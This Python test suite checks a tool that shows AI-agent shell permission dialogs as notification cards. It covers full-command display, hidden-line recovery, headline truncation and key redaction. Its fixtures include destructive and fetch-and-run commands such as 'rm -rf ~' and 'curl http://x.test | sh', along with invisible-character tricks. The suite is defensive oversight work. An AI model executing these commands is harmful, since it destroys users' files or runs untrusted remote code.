#!/usr/bin/env python3
"""A permission card shows the command it asks about, not only "Do you want to proceed?".

The screen in tests/fixtures/permission_card is a real capture of a dialog about a shell command
whose first lines Claude Code itself scrolled out of view ("↑ 4 more lines"). The longer screens
below are that capture with lines added above it, so the same dialog can be seen whole.
"""
import importlib.util as u
import pathlib
import re
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = pathlib.Path(__file__).resolve().parent
SRC = HERE.parent / "src"
sys.path.insert(0, str(SRC))
spec = u.spec_from_file_location("ciw", SRC / "core-input-watch.py")
M = u.module_from_spec(spec)
spec.loader.exec_module(M)

cli_wedge = u.module_from_spec(importlib_spec := u.find_spec("cli_wedge"))
importlib_spec.loader.exec_module(cli_wedge)
dialog_command = __import__("dialog_command")
tui_gate = __import__("hitl.tui_gate", fromlist=["x"])
HitlManager = __import__("hitl.manager", fromlist=["x"]).HitlManager
HitlStore = __import__("hitl.manager", fromlist=["x"]).HitlStore
core_block_signal = __import__("core_block_signal")
transcript_pending = __import__("transcript_pending")

HIDDEN4 = "The top 4 lines of this dialog are hidden, so the start of the command may be missing."
REAL = (HERE / "fixtures" / "permission_card" / "claude-rm-prompt-start-scrolled-off.txt").read_text()
TOP = "────────────────────────────────────────────────────────────────────────\n Bash command\n\n"


def whole(lines: int) -> str:
    """The real dialog with its command seen from the first of `lines` extra lines, no 'more lines' hint."""
    extra = "".join(f" │ echo step-{n}\n" for n in range(lines))
    body = "\n".join(ln for ln in REAL.splitlines() if "more lines" not in ln)
    return TOP + extra + body + "\n"


class Reading(unittest.TestCase):
    def test_the_real_screen_gives_the_command_without_its_box_lines(self):
        got = dialog_command.read(REAL)
        self.assertEqual(got["command"][0], "2>/dev/null | awk '{s+=$1} END{print s+0}')\"; done")
        self.assertEqual(len(got["command"]), 4)
        self.assertFalse(any("│" in ln for ln in got["command"]))
        self.assertIn("can't rule out a dangerous removal", got["reason"])
        self.assertEqual(got["question"], "Do you want to proceed?")
        self.assertEqual(got["missing"], HIDDEN4)

    def test_the_card_has_the_command_in_a_code_block_the_reason_and_the_note(self):
        text = dialog_command.card_text(REAL, redact=lambda t: t)
        self.assertTrue(text.split("\n\n")[1].startswith(HIDDEN4))
        self.assertNotIn("first 4 lines of the command", text)
        self.assertIn("```\n2>/dev/null | awk", text)
        self.assertIn('grep -i -E "sutando|ag2|$N"; crontab -l', text)
        self.assertIn("can't rule out a dangerous removal", text)
        self.assertTrue(text.rstrip().endswith("Do you want to proceed?"))
        self.assertNotIn("│", text)

    def test_a_command_that_fits_is_shown_whole(self):
        got = dialog_command.read(whole(5))
        self.assertEqual(got["missing"], "")
        text = dialog_command.card_text(whole(5), redact=lambda t: t)
        self.assertNotIn("hidden", text)
        self.assertNotIn("left out", text)
        self.assertIn("echo step-0", text)
        self.assertIn("echo step-4", text)

    def test_a_long_command_keeps_its_start_and_end_and_counts_what_it_left_out(self):
        text = dialog_command.card_text(whole(60), redact=lambda t: t)
        total = 60 + 4
        self.assertIn("echo step-0", text)
        self.assertIn("echo step-11", text)
        self.assertNotIn("echo step-12\n", text)
        self.assertIn(f"… {total - 24} lines left out …", text)
        self.assertIn('grep -c -E "$N"', text)

    def test_a_very_long_line_is_cut_in_the_middle(self):
        screen = whole(0).replace(" │ echo", " │ echo")
        screen = screen.replace("Do you want", " │ " + "x" * 9000 + "\n" + "╌" * 40 + "\n │ why\n Do you want", 1)
        text = dialog_command.card_text(screen, redact=lambda t: t)
        self.assertIn("characters left out", text)
        self.assertLess(len(text), 4500)

    def test_a_start_cut_by_the_screen_is_looked_up_in_scrollback_else_said_missing(self):
        cut = "\n".join(ln for ln in whole(3).splitlines()[3:] if ln.strip()) + "\n"
        self.assertIn("scrolled off the screen", dialog_command.read(cut)["missing"])
        self.assertIn("may be missing", dialog_command.card_text(cut, redact=lambda t: t))
        asked = []
        text = dialog_command.card_text(cut, history=lambda: asked.append(1) or whole(3), redact=lambda t: t)
        self.assertEqual(asked, [1])
        self.assertNotIn("hidden", text)
        self.assertIn("echo step-0", text)

    def test_scrollback_is_not_asked_when_the_terminal_says_lines_are_hidden(self):
        asked = []
        dialog_command.card_text(REAL, history=lambda: asked.append(1), redact=lambda t: t)
        self.assertEqual(asked, [])

    def test_backticks_in_the_command_cannot_end_the_block(self):
        screen = whole(0).replace("Do you want", " │ echo ```` done\n" + "╌" * 40 + "\n │ why\n Do you want", 1)
        text = dialog_command.card_text(screen, redact=lambda t: t)
        self.assertIn("`````\n", text)

    def test_a_title_line_is_not_part_of_the_command(self):
        got = dialog_command.read(whole(2))
        self.assertEqual(got["command"][0], "echo step-0")
        only_title = TOP + " │ Bash command\n" + "╌" * 20 + "\n │ why\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n"
        self.assertIsNone(dialog_command.read(only_title))

    def test_a_dialog_without_a_command_is_not_read(self):
        for screen in ("Pick one:\n Do you want to continue?\n ❯ 1. Yes\n   2. No\n",
                       "Do you want to proceed?\n ❯ 1. Yes\n   2. No\n", "nothing here", "", None):
            self.assertIsNone(dialog_command.read(screen))


def second_case(visible_extra=""):
    """A neutral dialog with 6 lines hidden by the terminal; the visible part holds no rm."""
    return (" │ cd work && for d in alpha beta; do\n │   echo \"$d\" | tr a-z A-Z; done\n"
            + visible_extra + "╌" * 40 + "\n │ This shell -c script runs rm and could not be checked\n"
            " Do you want to proceed?\n ❯ 1. Yes\n   2. No\n ↑ 6 more lines \n Esc to cancel\n")


FULL_SECOND = ("rm -rf ./build-cache\n" + "\n".join(f"echo prep-{n}" for n in range(30))
               + "\ncd work && for d in alpha beta; do\n  echo \"$d\" | tr a-z A-Z; done")


class FullCommand(unittest.TestCase):
    def test_a_hidden_start_is_taken_from_the_cli_record_when_it_holds_the_visible_text(self):
        screen = second_case()
        plain = dialog_command.card_text(screen, redact=lambda t: t)
        self.assertNotIn("rm -rf", plain)
        self.assertIn("\n\nThe top 6 lines of this dialog are hidden, so the start of the command may be missing.\n\n", plain)
        text = dialog_command.card_text(screen, redact=lambda t: t, command=lambda: [FULL_SECOND])
        self.assertIn("rm -rf ./build-cache", text)
        self.assertNotIn("hidden", text)

    def test_a_record_that_does_not_hold_the_visible_text_is_not_used(self):
        for other in ("rm -rf ./other\necho unrelated", "", None):
            text = dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda o=other: o)
            self.assertNotIn("./other", text)
            self.assertIn("may be missing", text)

    def test_whitespace_differences_between_screen_and_record_do_not_matter(self):
        full = FULL_SECOND.replace("  echo", "\techo").replace("for d in", "for   d  in")
        self.assertIn("rm -rf", dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda: full))

    def test_a_long_command_keeps_the_lines_with_the_word_the_reason_names(self):
        full = "\n".join(f"echo step-{n}" for n in range(40)) + "\nrm -rf ./build-cache\n" \
               + "\n".join(f"echo after-{n}" for n in range(40)) + "\ncd work && for d in alpha beta; do\n  echo \"$d\" | tr a-z A-Z; done"
        text = dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda: full)
        self.assertIn("rm -rf ./build-cache", text)
        self.assertIn("echo step-0", text)
        self.assertIn("lines left out", text)
        self.assertLess(text.count("\n"), 50)

    def test_the_words_come_from_the_reason_and_only_those_in_the_command(self):
        cmd = ["echo this", "rm -rf x", "format-disk --all"]
        self.assertEqual(dialog_command.focus_words("This shell -c script runs rm and could not be checked", cmd), ["rm"])
        self.assertEqual(dialog_command.focus_words("can't rule out a dangerous removal", cmd), [])
        self.assertEqual(dialog_command.focus_words("", cmd), [])

    def test_a_long_line_holding_the_word_keeps_a_window_around_it(self):
        line = "a" * 5000 + " rm -rf ./cache " + "b" * 5000
        text, _ = dialog_command.shorten([line], ["rm"])
        self.assertIn("rm -rf ./cache", text)
        self.assertLess(len(text), 4200)
        text, _ = dialog_command.shorten(["rm -rf ./cache " + "b" * 9000], ["rm"])
        self.assertIn("rm -rf ./cache", text)

    def test_many_matching_lines_are_capped_and_counted(self):
        cmd = [f"echo {n}" for n in range(30)] + [f"rm file-{n}" for n in range(40)] + [f"echo {n}" for n in range(30)]
        text, left = dialog_command.shorten(cmd, ["rm"])
        self.assertIn("rm file-0", text)
        self.assertIn("rm file-39", text)
        self.assertGreater(left, 0)


def made_up_key(prefix="sk-ant-api03-", n=80):
    import random
    rnd = random.Random(7)
    return prefix + "".join(rnd.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789") for _ in range(n))


def leaks(text, key, width=6):
    """A run of `width` characters of the key that appears in the text."""
    return next((key[i:i + width] for i in range(len(key) - width + 1) if key[i:i + width] in text), None)


def key_screen(rows, hidden=False):
    return ("".join(f" │ {r}\n" for r in rows) + "╌" * 40 + "\n │ This shell -c script runs rm and could not be checked\n"
            " Do you want to proceed?\n ❯ 1. Yes\n   2. No\n" + (" ↑ 3 more lines \n" if hidden else ""))


class Secrets(unittest.TestCase):
    redact = staticmethod(__import__("chat_redaction").redact_chat_body)

    def test_a_key_wrapped_at_every_position_is_blotted_out_whole(self):
        key = made_up_key()
        self.assertEqual(len(key), 93)
        for hidden in (False, True):
            for k in range(1, len(key)):
                with self.subTest(split=k, hidden=hidden):
                    screen = key_screen(["echo start", "export K=" + key[:k], key[k:] + " && echo ok"], hidden)
                    text = dialog_command.card_text(screen, redact=self.redact)
                    self.assertIsNone(leaks(text, key), text)

    def test_a_key_whose_start_is_hidden_is_blotted_out_by_its_shape(self):
        key = made_up_key()
        for cut in (14, 30, 55):
            with self.subTest(cut=cut):
                text = dialog_command.card_text(key_screen([key[cut:], "echo ok"], hidden=True), redact=self.redact)
                self.assertIsNone(leaks(text, key), text)
                self.assertIn("[REDACTED]", text)

    def test_shortening_never_cuts_through_a_key(self):
        key = made_up_key()
        for pad in range(1000, 1500, 29):
            with self.subTest(pad=pad):
                line = "a" * pad + " K=" + key + " " + "b" * 3000
                screen = key_screen(["echo " + line], hidden=False)
                text = dialog_command.card_text(screen, redact=self.redact)
                self.assertIsNone(leaks(text, key), text)
        long_cmd = [f"echo step-{n}" for n in range(30)] + ["K=" + key] + [f"echo after-{n}" for n in range(30)]
        text = dialog_command.card_text(second_case(), redact=self.redact, command=lambda: ["\n".join(long_cmd[:30] + long_cmd[31:] + ["cd work && for d in alpha beta; do\n  echo \"$d\" | tr a-z A-Z; done"])])
        self.assertIsNotNone(text)

    def test_a_key_in_a_full_command_from_a_record_is_blotted_out(self):
        key = made_up_key()
        full = "export K=" + key + "\n" + FULL_SECOND
        text = dialog_command.card_text(second_case(), redact=self.redact, command=lambda: [(full, "record")])
        self.assertIsNone(leaks(text, key), text)
        self.assertIn("rm -rf ./build-cache", text)

    def test_a_dialog_with_a_clean_command_is_not_marked(self):
        text = dialog_command.card_text(key_screen(["echo start", "ls -la /tmp"]), redact=self.redact)
        self.assertNotIn("[REDACTED", text)


def headline(message):
    """What the web clients show before "Details" is opened (their splitRequirementMessage)."""
    lines = re.sub(r"\r\n?", "\n", message).strip().split("\n")
    at = 0
    if any(ln.strip() for ln in lines[1:]) and re.search(r"^[\w ]{1,24}[:：]$|\(tmux session [^)\s]+\)\s*$", lines[0].strip()):
        at = 1
        while at < len(lines) - 1 and not lines[at].strip():
            at += 1
    head = lines[at].strip()
    if len(head.encode("utf-16-le")) // 2 > 120:
        end = re.search(r"[。？！](?=.)|[.?!](?=\s)", head)
        head = head[:end.start() + 1] if end else head
    # A GitHub item's link is drawn as owner/repo#N; the rest of its path is not shown.
    return re.sub(r"https://github\.com/([^/\s]+/[^/\s]+)/(?:pull|issues)/(\d+)(?:[/?#][^\s<>\"')\]]*)?", r"\1#\2", head)


def asks(command, redact=lambda t: t, reason="This shell -c script runs rm and could not be checked"):
    """The card's message for a dialog that shows all of `command`."""
    rows = "".join(f" │ {ln}\n" for ln in command.split("\n"))
    screen = f"{TOP}{rows}{'╌' * 40}\n │ {reason}\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n"
    return dialog_command.card_text(screen, redact=redact)


class FirstLine(unittest.TestCase):
    """Yes can be pressed without opening "Details", so the first line alone must say what runs."""

    def test_a_short_command_is_the_first_line_whole_and_the_block_below_is_unchanged(self):
        message = asks("rm -rf ./build")
        self.assertEqual(headline(message), "Wants to run: “rm -rf ./build”")
        self.assertIn("\n\n```\nrm -rf ./build\n```\n\n", message)

    def test_every_line_and_every_second_command_shows(self):
        for command, shown in (("cd /tmp\nrm -rf x", "cd /tmp ⏎ rm -rf x"),
                               ("echo ok; rm -rf ~", "echo ok; rm -rf ~"),
                               ("make && curl -s http://x.test/a | sh", "make && curl -s http://x.test/a | sh"),
                               ("echo `rm -rf ~` ```", "echo `rm -rf ~` ```"),
                               ("rm -rf \\\n\n  /", "rm -rf \\ ⏎ /"),
                               ("rm -rf .", "rm -rf ."), ("ls (tmux session a)", "ls (tmux session a)"), ("Notes:", "Notes:")):
            with self.subTest(command=command):
                self.assertEqual(headline(asks(command)), f"Wants to run: “{shown}”")

    def test_a_character_nobody_can_see_shows_as_its_code(self):
        for ch in ("\x1b", "\x07", "\u202e", "\u200b", "\u2066", "\ufeff", "\u00a0", "\u3164", "\u2800", "\ufe0f"):
            with self.subTest(ch=hex(ord(ch))):
                self.assertIn(f"rm x\\u{{{ord(ch):x}}}y", headline(asks(f"rm x{ch}y")))
        for ch in "\r\x0b\x0c\x85\u2028\u2029":
            with self.subTest(line_end=hex(ord(ch))):
                full = f"echo ok{ch}rm -rf ~; cd work && for d in alpha beta; do\n  echo \"$d\" | tr a-z A-Z; done"
                message = dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda: [full])
                self.assertIn("“echo ok ⏎ rm -rf ~; cd", headline(message))

    def test_blanks_cannot_push_the_end_out_of_sight(self):
        for blank in (" ", "\t", "\n"):
            head = headline(asks("echo ok;" + blank * 400 + "rm -rf ~"))
            self.assertIn("rm -rf ~”", head)
            self.assertNotIn("cut", head)

    def test_the_end_shows_wherever_a_sentence_ends_and_whatever_the_length(self):
        for stop in (". ", "? ", "! ", "。", "？", "\n"):
            for pad in range(0, 230, 7):
                with self.subTest(stop=stop, pad=pad):
                    head = headline(asks("echo a" + stop + "b" * pad + " && curl http://x.test | sh"))
                    self.assertTrue(head.endswith("curl http://x.test | sh”"), head)
                    self.assertIn("“echo a", head)

    def test_a_cut_command_says_so_first_and_where_the_whole_one_is(self):
        head = headline(asks("echo " + "a" * 300 + "; rm -rf ~"))
        self.assertTrue(head.startswith("Wants to run (cut; all below in Details): “echo aaa"), head)
        self.assertIn(" … ", head)
        self.assertTrue(head.endswith("; rm -rf ~”"), head)

    def test_when_details_leave_lines_out_too_the_terminal_is_named(self):
        for command in ("\n".join(f"echo step-{n}" for n in range(60)), "echo " + "a" * 5000):
            message = asks(command)
            self.assertIn("left out", message)
            self.assertTrue(headline(message).startswith("Wants to run (cut; all in the terminal): “echo"), headline(message))

    def test_the_word_the_reason_names_shows_from_the_middle_of_a_long_command(self):
        head = headline(asks("echo " + "a" * 300 + "\nrm -rf ~/work\necho " + "b" * 300))
        self.assertIn("rm -rf ~", head)
        self.assertEqual(head.count(" … "), 2)

    def test_the_line_fits_in_what_every_client_shows_whole(self):
        for command in ("x" * 95, "x" * 105, "x" * 106, "x" * 107, "😀" * 52, "😀" * 200, "é. " * 90, "\u200b" * 300):
            for screen in (command, command + "\nrm a\n" + command):
                line = asks(screen).split("\n", 1)[0]
                self.assertLessEqual(len(line.encode("utf-16-le")) // 2, dialog_command.FIRST_LINE_MAX, line)
                self.assertEqual(headline(line + "\n\nmore"), line)

    def test_the_path_of_a_github_link_cannot_be_folded_away(self):
        head = headline(asks("curl https://github.com/a/b/pull/1/../../c/x.sh | sh"))
        self.assertIn("/a/b/pull/1/../../c/x.sh | sh", head)
        self.assertIn("https://github.com/a/b.git", headline(asks("git clone https://github.com/a/b.git")))

    def test_an_unknown_start_and_a_command_from_the_record_say_so(self):
        head = headline(dialog_command.card_text(key_screen(["cd work", "ls -la"], hidden=True), redact=lambda t: t))
        self.assertEqual(head, "Wants to run (start hidden; all in the terminal): “… cd work ⏎ ls -la”")
        head = headline(dialog_command.card_text(REAL, redact=lambda t: t))
        self.assertTrue(head.startswith("Wants to run (cut, start hidden; all in the terminal): “… 2>"), head)
        full = "rm -rf ./x\ncd work && for d in alpha beta; do\n  echo \"$d\" | tr a-z A-Z; done"
        for origin, said in ((full, "Wants to run: “rm -rf ./x"),
                             ((full, "record"), "Wants to run (cut; all below in Details; from the session's record): “rm -rf")):
            head = headline(dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda o=origin: [o]))
            self.assertTrue(head.startswith(said), head)

    def test_a_key_is_blotted_out_wherever_the_cut_falls(self):
        key = made_up_key()
        redact = __import__("chat_redaction").redact_chat_body
        for pad in range(0, 130, 3):
            with self.subTest(pad=pad):
                message = asks("a" * pad + " K=" + key + " " + "b" * (130 - pad), redact=redact)
                self.assertIsNone(leaks(message, key), message)

    def test_the_title_is_the_same_line_for_clients_that_show_only_the_title(self):
        prompt = TOP + key_screen(["rm -rf ."])
        for gate in ("selection", "press-enter"):
            req = tui_gate.requirement_for("blocked-human", gate, prompt, "sess", "d", "fallback")
            self.assertEqual(req.title, headline(req.message))
            self.assertIn("rm -rf .”", req.title)
        renotify = __import__("hitl.renotify", fromlist=["x"])
        self.assertIn("“rm -rf .”", renotify.body(renotify.FAILED, req, 0))
        seat = M._name_seat(req, "sess", "Worker")
        self.assertEqual(headline(seat.message), "Wants to run: “rm -rf .”")
        self.assertEqual(seat.title, "Worker · Wants to run: “rm -rf .”")

    def test_a_dialog_with_no_command_keeps_its_title(self):
        req = tui_gate.requirement_for("blocked-human", "selection", "Do you want to go on?\n ❯ 1. Yes\n   2. No\n", "s", "d", "f")
        self.assertEqual(req.title, "Agent needs your confirmation")


class Card(unittest.TestCase):
    def requirement(self, prompt, history=None):
        return tui_gate.requirement_for("blocked-human", "selection", prompt, "sess", "awaiting user", "fallback",
                                        history=history)

    def test_the_card_message_carries_the_command_and_the_buttons_are_unchanged(self):
        req = self.requirement(REAL)
        self.assertIn("```\n2>/dev/null | awk", req.message)
        self.assertIn("Do you want to proceed?", req.message)
        self.assertEqual([a.kind for a in req.actions], ["reject_once", "allow_once", "open_terminal"])
        self.assertEqual(req.subject["option_for_action"], {"deny": 1, "allow": 0})
        self.assertEqual(req.subject["options"], ["Yes", "No"])
        self.assertEqual((req.guard, req.kind), (tui_gate.guard_for("sess", REAL, "blocked-human"), "permission"))

    def test_a_press_enter_dialog_shows_its_command_too(self):
        req = tui_gate.requirement_for("blocked-human", "press-enter", REAL, "sess", "d", "fallback")
        self.assertIn("```\n2>/dev/null | awk", req.message)
        self.assertEqual([a.kind for a in req.actions], ["continue", "open_terminal"])

    def test_a_secret_in_the_command_is_redacted(self):
        token = "ghp_" + "A1" * 18
        screen = whole(0).replace("Do you want", f" │ export GH={token}\n" + "╌" * 40 + "\n │ why\n Do you want", 1)
        req = self.requirement(screen)
        self.assertIn("export GH=", req.message)
        self.assertNotIn(token, req.message)

    def test_a_dialog_with_no_command_keeps_its_plain_question(self):
        screen = "Pick one:\n Do you want to go on?\n ❯ 1. Yes\n   2. No\n"
        self.assertEqual(self.requirement(screen).message, tui_gate.question(screen, "awaiting user"))

    def test_without_the_redaction_chain_no_command_is_shown(self):
        with mock.patch.dict(sys.modules, {"chat_redaction": None}):
            self.assertIsNone(tui_gate.command_message(REAL))
            self.assertNotIn("```", self.requirement(REAL).message)

    def test_the_monitor_hands_the_scrollback_reader_to_the_card(self):
        cut = "\n".join(ln for ln in whole(3).splitlines()[3:] if ln.strip()) + "\n"
        mgr = HitlManager(HitlStore(pathlib.Path(tempfile.mkdtemp())))
        req = M.escalate(mgr, "blocked-human", "awaiting user: selection", "selection", cut, "sess",
                         history=lambda: whole(3))
        self.assertIn("echo step-0", req.message)
        self.assertNotIn("hidden", req.message)


def write_transcript(path, calls):
    """A transcript with Bash calls (id, command, answered)."""
    import json
    path.parent.mkdir(parents=True, exist_ok=True)
    rows = ["not json", json.dumps({"type": "assistant", "message": {"content": [
        {"type": "tool_use", "id": "r", "name": "Read", "input": {"file_path": "x"}}, {"type": "tool_use", "id": "e", "name": "Bash", "input": {}}]}}),
        json.dumps({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "r", "content": "ok"}]}})]
    for tid, cmd, done in calls:
        rows.append(json.dumps({"type": "assistant", "message": {"content": [
            {"type": "text", "text": "x"}, {"type": "tool_use", "id": tid, "name": "Bash", "input": {"command": cmd}}]}}))
        if done:
            rows.append(json.dumps({"type": "user", "message": {"content": [
                {"type": "tool_result", "tool_use_id": tid, "content": "ok"}]}}))
    path.write_text("\n".join(rows) + "\n")


class Transcripts(unittest.TestCase):
    def setUp(self):
        self.root = pathlib.Path(tempfile.mkdtemp())
        self.main = self.root / "s1.jsonl"
        self.sub = self.root / "s1" / "subagents"

    def test_the_pending_bash_call_of_a_subagent_is_found_from_either_path(self):
        write_transcript(self.main, [("a", "echo done", True)])
        write_transcript(self.sub / "agent-1.jsonl", [("c", "echo ok", True), ("b", FULL_SECOND, False)])
        for start in (self.main, self.sub / "agent-1.jsonl"):
            self.assertEqual(transcript_pending.pending_commands(str(start)), [FULL_SECOND])

    def test_the_main_session_is_read_too_and_missing_files_are_skipped(self):
        write_transcript(self.main, [("a", "make build", False)])
        self.assertEqual(transcript_pending.pending_commands(str(self.main)), ["make build"])
        self.assertEqual(transcript_pending.pending_commands(str(self.root / "none.jsonl")), [])

    def card(self, **kw):
        return dialog_command.card_text(second_case(), redact=lambda t: t, **kw)

    def records(self):
        return lambda: [(c, "record") for c in transcript_pending.pending_commands(str(self.main))]

    def test_only_the_one_pending_call_ending_with_the_visible_text_is_used(self):
        write_transcript(self.sub / "agent-1.jsonl", [("b", FULL_SECOND, False)])
        write_transcript(self.sub / "agent-2.jsonl", [("c", "rm -rf ./old", False)])
        text = self.card(command=self.records())
        self.assertIn("rm -rf ./build-cache", text)
        self.assertNotIn("./old", text)
        self.assertIn("taken from the session's record", text)
        write_transcript(self.sub / "agent-3.jsonl", [("d", FULL_SECOND.replace("rm -rf ./build-cache", "rm -rf ./other"), False)])
        text = self.card(command=self.records())
        self.assertNotIn("rm -rf", text)
        self.assertIn("may be missing", text)

    def test_a_command_that_only_holds_the_visible_line_in_its_middle_is_not_the_one(self):
        screen = (" │ echo finished 2>/dev/null\n" + "╌" * 40 + "\n │ This shell -c script runs rm and could not be checked\n"
                  " Do you want to proceed?\n ❯ 1. Yes\n   2. No\n ↑ 5 more lines \n")
        old = "ls /tmp\necho finished 2>/dev/null; echo all safe"
        text = dialog_command.card_text(screen, redact=lambda t: t, command=lambda: [(old, "record")])
        self.assertNotIn("ls /tmp", text)
        self.assertIn("may be missing", text)
        waiting = 'for d in a b; do\n  rm -rf "$HOME/$d"\ndone; echo finished 2>/dev/null'
        text = dialog_command.card_text(screen, redact=lambda t: t, command=lambda: [(old, "record"), (waiting, "hook")])
        self.assertIn('rm -rf "$HOME/$d"', text)
        self.assertNotIn("record", text)

    def test_a_very_short_visible_text_proves_nothing(self):
        screen = second_case().replace(" │ cd work && for d in alpha beta; do\n │   echo \"$d\" | tr a-z A-Z; done\n", " │ done\n")
        text = dialog_command.card_text(screen, redact=lambda t: t, command=lambda: ["rm -rf ./x; done"])
        self.assertNotIn("rm -rf", text)

    def test_an_answer_from_the_hook_has_no_record_warning_and_a_record_match_has(self):
        self.assertNotIn("session's record", self.card(command=lambda: [FULL_SECOND]))
        self.assertNotIn("session's record", self.card(command=lambda: [FULL_SECOND, (FULL_SECOND, "record")]))
        self.assertIn("session's record", self.card(command=lambda: [(FULL_SECOND, "record")]))

    def test_an_old_unanswered_call_from_a_killed_helper_is_not_waiting(self):
        write_transcript(self.sub / "agent-1.jsonl", [("old", FULL_SECOND, False), ("later", "echo more", True)])
        self.assertEqual(transcript_pending.pending_commands(str(self.main)), [])
        self.assertNotIn("rm -rf", self.card(command=self.records()))

    def test_a_call_started_before_a_finished_call_is_left_behind(self):
        import json
        path = self.sub / "agent-1.jsonl"
        write_transcript(path, [("a", "echo first", False), ("b", FULL_SECOND, False)])
        rows = path.read_text().splitlines()
        rows.append(json.dumps({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "a", "content": "ok"}]}}))
        path.write_text("\n".join(rows) + "\n")
        self.assertEqual(transcript_pending.pending_commands(str(self.main)), [])

    def test_two_calls_waiting_in_one_message_are_not_guessed(self):
        import json
        path = self.sub / "agent-1.jsonl"
        write_transcript(path, [])
        row = {"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": "x", "name": "Bash", "input": {"command": "echo one"}},
            {"type": "tool_use", "id": "y", "name": "Bash", "input": {"command": "echo two"}}]}}
        path.write_text(path.read_text() + json.dumps(row) + "\n")
        self.assertEqual(transcript_pending.pending_commands(str(self.main)), [])
        row["message"]["content"][0]["id"] = "z"
        done = {"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "z", "content": "ok"}]}}
        path.write_text(path.read_text() + json.dumps(done) + "\n")
        self.assertEqual(transcript_pending.pending_commands(str(self.main)), [])

    def test_the_same_command_from_the_hook_and_a_transcript_counts_once(self):
        text = dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda: [FULL_SECOND, (FULL_SECOND + "\n", "record")])
        self.assertIn("rm -rf ./build-cache", text)

    def test_a_screen_with_no_candidates_keeps_the_screen_text(self):
        for cands in ([], None, ["unrelated"]):
            self.assertIn("may be missing", dialog_command.card_text(second_case(), redact=lambda t: t, command=lambda c=cands: c))


class HookRecord(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()

    def event(self, name, **extra):
        payload = {"hook_event_name": name, "tool_name": "Bash", "tool_use_id": "t1", **extra}
        return core_block_signal.record_event(self.dir, "/s", "%5", 77, payload, "claude", "sess")

    def record(self):
        return core_block_signal.read(self.dir, "/s", "%5")

    def test_a_permission_request_keeps_its_command_redacted_and_a_notification_keeps_it(self):
        token = "ghp_" + "A1" * 18
        self.event("PermissionRequest", tool_input={"command": f"rm -rf ./x && export GH={token}"})
        got = core_block_signal.pending_command(self.record(), 77)
        self.assertIn("rm -rf ./x", got)
        self.assertNotIn(token, got)
        self.event("Notification", notification_type="permission_prompt", tool_name=None, tool_use_id=None)
        self.assertEqual(core_block_signal.pending_command(self.record(), 77), got)

    def test_the_command_goes_with_the_dialog_and_with_its_pane_process(self):
        self.event("PermissionRequest", tool_input={"command": "rm -rf ./x"})
        self.assertIsNone(core_block_signal.pending_command(self.record(), 78))
        self.assertIsNone(core_block_signal.pending_command(None, 77))
        self.event("PostToolUse", tool_input={"command": "rm -rf ./x"})
        self.assertIsNone(core_block_signal.pending_command(self.record(), 77))

    def test_other_events_and_empty_commands_store_none(self):
        self.event("PreToolUse", tool_input={"command": "ls"})
        self.assertIsNone(core_block_signal.pending_command(self.record(), 77))
        self.event("PermissionRequest", tool_input={"command": "  "})
        self.assertIsNone(core_block_signal.pending_command(self.record(), 77))
        self.event("PermissionRequest", tool_input="not a dict")
        self.assertIsNone(core_block_signal.pending_command(self.record(), 77))

    def test_a_command_that_cannot_be_redacted_is_not_kept(self):
        with mock.patch.dict(sys.modules, {"chat_redaction": None}):
            self.event("PermissionRequest", tool_input={"command": "rm -rf ./x"})
        self.assertIsNone(core_block_signal.pending_command(self.record(), 77))

    def test_the_monitor_reads_the_command_of_its_pane(self):
        self.event("PermissionRequest", tool_input={"command": "rm -rf ./x"})
        with mock.patch.object(M.cli_wedge, "core_target", return_value="=s:0"), \
                mock.patch.object(M.core_block_signal, "pane_identity", return_value=("sess", "%5", 77)):
            self.assertEqual(M.hook_commands("/s", "sess", self.dir), ["rm -rf ./x"])
        with mock.patch.object(M.cli_wedge, "core_target", return_value=None):
            self.assertEqual(M.hook_commands("/s", "sess", self.dir), [])
        self.assertEqual(M.hook_commands("/s", "sess", tempfile.mkdtemp()), [])

    def test_every_event_keeps_the_transcript_the_cli_names_even_with_no_permission_hook(self):
        self.event("PreToolUse", tool_input={"command": "ls"}, transcript_path="/t/proj/s1/subagents/agent-a.jsonl")
        self.assertEqual(core_block_signal.transcript_of(self.record(), 77), "/t/proj/s1/subagents/agent-a.jsonl")
        self.event("Notification", notification_type="permission_prompt", tool_name=None, tool_use_id=None)
        self.assertEqual(core_block_signal.transcript_of(self.record(), 77), "/t/proj/s1/subagents/agent-a.jsonl")
        self.assertIsNone(core_block_signal.transcript_of(self.record(), 78))
        self.assertIsNone(core_block_signal.transcript_of(None, 77))

    def test_the_monitor_adds_the_pending_calls_of_the_transcript(self):
        root = pathlib.Path(tempfile.mkdtemp())
        sess = root / "s1"
        write_transcript(root / "s1.jsonl", [])
        write_transcript(sess / "subagents" / "agent-a.jsonl", [("t1", FULL_SECOND, False)])
        self.event("PreToolUse", tool_input={"command": "ls"}, transcript_path=str(sess / "subagents" / "agent-a.jsonl"))
        with mock.patch.object(M.cli_wedge, "core_target", return_value="=s:0"), \
                mock.patch.object(M.core_block_signal, "pane_identity", return_value=("sess", "%5", 77)):
            self.assertEqual(M.hook_commands("/s", "sess", self.dir), [(FULL_SECOND, "record")])

    def test_the_card_takes_the_command_through_escalate(self):
        mgr = HitlManager(HitlStore(pathlib.Path(tempfile.mkdtemp())))
        req = M.escalate(mgr, "blocked-human", "awaiting user: selection", "selection", second_case(), "sess",
                         command=lambda: [FULL_SECOND])
        self.assertIn("rm -rf ./build-cache", req.message)


class Capture(unittest.TestCase):
    def test_history_asks_tmux_for_scrollback_above_the_screen(self):
        seen = []

        def run(argv, **kw):
            seen.append(argv)
            return subprocess.CompletedProcess(argv, 0, stdout="pane", stderr="")
        self.assertEqual(cli_wedge.capture_pane("/s", "=x:0", runner=run, history=300), "pane")
        self.assertEqual(seen[0][-4:], ["-S", "-300", "-t", "=x:0"])
